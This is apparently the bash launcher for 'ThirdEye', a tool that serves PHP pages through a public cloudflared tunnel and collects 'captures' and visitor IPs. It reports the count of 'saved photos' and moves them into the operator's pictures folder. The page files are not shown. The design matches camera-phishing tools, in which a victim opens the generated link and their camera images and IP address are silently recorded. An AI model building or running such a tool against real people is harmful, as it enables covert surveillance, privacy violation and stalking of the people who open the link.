#!/bin/bash

# Author: Haitham Aouati
# GitHub: github.com/haithamaouati

# Colors
nc="\e[0m"
bold="\e[1m"
underline="\e[4m"
bold_green="\e[1;32m"
bold_red="\e[1;31m"
red="\e[0;31m"
bold_yellow="\e[1;33m"

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
LOCAL_IMAGES_DIR="$SCRIPT_DIR/images"
DEST_DIR="$HOME/storage/pictures"
SESSION_LOG="$SCRIPT_DIR/.session_captures.log"

# Dependency check
for cmd in php cloudflared; do
    if ! command -v "$cmd" &>/dev/null; then
        echo "Error: $cmd is required but not installed." >&2
        exit 1
    fi
done

if [ ! -d "$DEST_DIR" ]; then
    echo "Error: $DEST_DIR does not exist." >&2
    exit 1
fi

mkdir -p "$LOCAL_IMAGES_DIR"

if [ ! -f "$SCRIPT_DIR/ip_logs.txt" ]; then
    touch "$SCRIPT_DIR/ip_logs.txt"
fi

# ASCII Banner
banner() {
    clear
    echo -e "${bold_green}"
    cat <<"EOF"
⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡀⣼⣴⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣷⡟⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⢸⣦⣠⡀⠀⠀⠀⠀⢸⡿⠀⠸⣧⠀⠀⠀⠀⠀⠀⣧⣾⠀⠀⠀
⠀⠀⠸⡇⠉⠻⣄⠀⠀⠀⣾⠁⠀⠀⢹⡆⠀⠀⢀⣴⠟⠁⣿⠀⠀⠀
⠀⠀⠀⣻⠀⠀⠈⠳⣄⠀⣿⠀⣤⣤⢸⣇⠀⣠⠞⠁⠀⢰⠇⠀⠀⠀
⠀⠀⠀⠐⢧⡀⣴⣦⢻⡄⣿⠀⢿⠟⢈⡟⣸⢃⣴⡄⢀⠞⠀⠀⠀⠀
⠀⠀⠀⠀⠈⠻⢮⡛⠀⢳⢻⣆⠀⠀⣼⢇⠃⠈⢛⡵⠋⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠛⠢⣜⡆⢻⡄⣸⠏⣼⡤⠖⠛⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠃⠀⢿⡏⠀⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
EOF
    echo -e "         ThirdEye${nc}\n"
    echo -e " Author: Haitham Aouati"
    echo -e " GitHub: ${underline}github.com/haithamaouati${nc}\n"
}

# Ask the user for server mode choice
main_menu() {
    echo -e "Choose your running mode:\n"
    echo -e "${bold}[1]${nc} Cloudflared Tunnel"
    echo -e "${bold}[2]${nc} Localhost (127.0.0.1:8080)"
    echo -e "${bold_red}[3]${nc} Exit\n"
    echo -e -n "Choice: "
    read choice
    sleep 1

    case $choice in
        1)
            run_public
            ;;
        2)
            run_local
            ;;
        3)
            echo -e "\n${bold_red}Goodbye!${nc}\n"
            pkill -f "php -S 127.0.0.1:8080" 2>/dev/null
            exit 0
            ;;
        *)
            echo -e "\n${bold_red}[!]${nc} Invalid option. Please try again."
            sleep 2
            main_menu
            ;;
    esac
}

move_images_to_dest() {
    local saved_count=0
    local final_dir="$DEST_DIR/images"

    if [ -f "$SESSION_LOG" ]; then
        saved_count=$(wc -l < "$SESSION_LOG" 2>/dev/null || echo 0)
    fi

    mkdir -p "$DEST_DIR"

    if [ -d "$LOCAL_IMAGES_DIR" ]; then
        if [ -e "$final_dir" ]; then
            # Merge into existing destination folder, then remove the source folder
            cp -r "$LOCAL_IMAGES_DIR"/. "$final_dir"/ 2>/dev/null && rm -rf "$LOCAL_IMAGES_DIR"
        else
            mv "$LOCAL_IMAGES_DIR" "$DEST_DIR/" 2>/dev/null
        fi
    fi

    echo ""
    echo -e "Stopped. Saved photos: ${bold_green}${saved_count}${nc} | Save path: ${bold_green}${final_dir}${nc}"
}

monitor_session() {
    local last_wait_tick=0
    local old_stty=""
    local key=""

    if [ -t 0 ]; then
        old_stty=$(stty -g 2>/dev/null)
        stty -icanon -echo min 0 time 1 2>/dev/null
    fi

    while true; do
        local now_epoch
        now_epoch=$(date +%s)
        if [ $((now_epoch - last_wait_tick)) -ge 3 ]; then
            echo -e "Please wait ($(date '+%Y-%m-%d %H:%M:%S')). Press ${bold}${red}Q${nc} to stop recording."
            last_wait_tick="$now_epoch"
        fi

        if [ -t 0 ]; then
            IFS= read -r -n 1 key
            if [[ "$key" == "q" || "$key" == "Q" ]]; then
                break
            fi
        else
            sleep 1
        fi
    done

    if [ -n "$old_stty" ]; then
        stty "$old_stty" 2>/dev/null
    fi

    move_images_to_dest
}

# Cloudflared Tunnel
run_public() {
    : > "$SESSION_LOG"

    php -S 127.0.0.1:8080 -t "$SCRIPT_DIR" "$SCRIPT_DIR/router.php" > /dev/null 2>&1 &
    PHP_PID=$!

    local tunnel_log
    tunnel_log=$(mktemp)

    cleanup() {
        kill "$PHP_PID" "$TUNNEL_PID" 2>/dev/null
        wait "$PHP_PID" "$TUNNEL_PID" 2>/dev/null
        rm -f "$tunnel_log"
    }
    trap cleanup EXIT INT TERM

    cloudflared tunnel --url 127.0.0.1:8080 > "$tunnel_log" 2>&1 &
    TUNNEL_PID=$!

    local url=""
    for _ in $(seq 1 30); do
        url=$(grep -oE 'https://[a-z0-9-]+\.trycloudflare\.com' "$tunnel_log" | head -n 1)
        if [ -n "$url" ]; then
            break
        fi
        sleep 1
    done

    echo "Link generated."
    if [ -n "$url" ]; then
        echo -e "URL: ${bold_green}${url}${nc}"
    else
        echo -e "URL: ${bold_green}https://127.0.0.1:8080${nc}"
    fi

    echo ""
    monitor_session

    cleanup
    trap - EXIT INT TERM
}

# Run server on localhost (No Tunneling)
run_local() {
    : > "$SESSION_LOG"

    php -S 127.0.0.1:8080 -t "$SCRIPT_DIR" "$SCRIPT_DIR/router.php" > /dev/null 2>&1 &
    PHP_PID=$!

    trap 'kill "$PHP_PID" 2>/dev/null; exit 0' INT TERM
    echo "Link generated."
    echo -e "URL: ${bold_green}http://127.0.0.1:8080${nc}"
    echo ""

    monitor_session

    kill "$PHP_PID" 2>/dev/null
    wait "$PHP_PID" 2>/dev/null
}

banner
main_menu
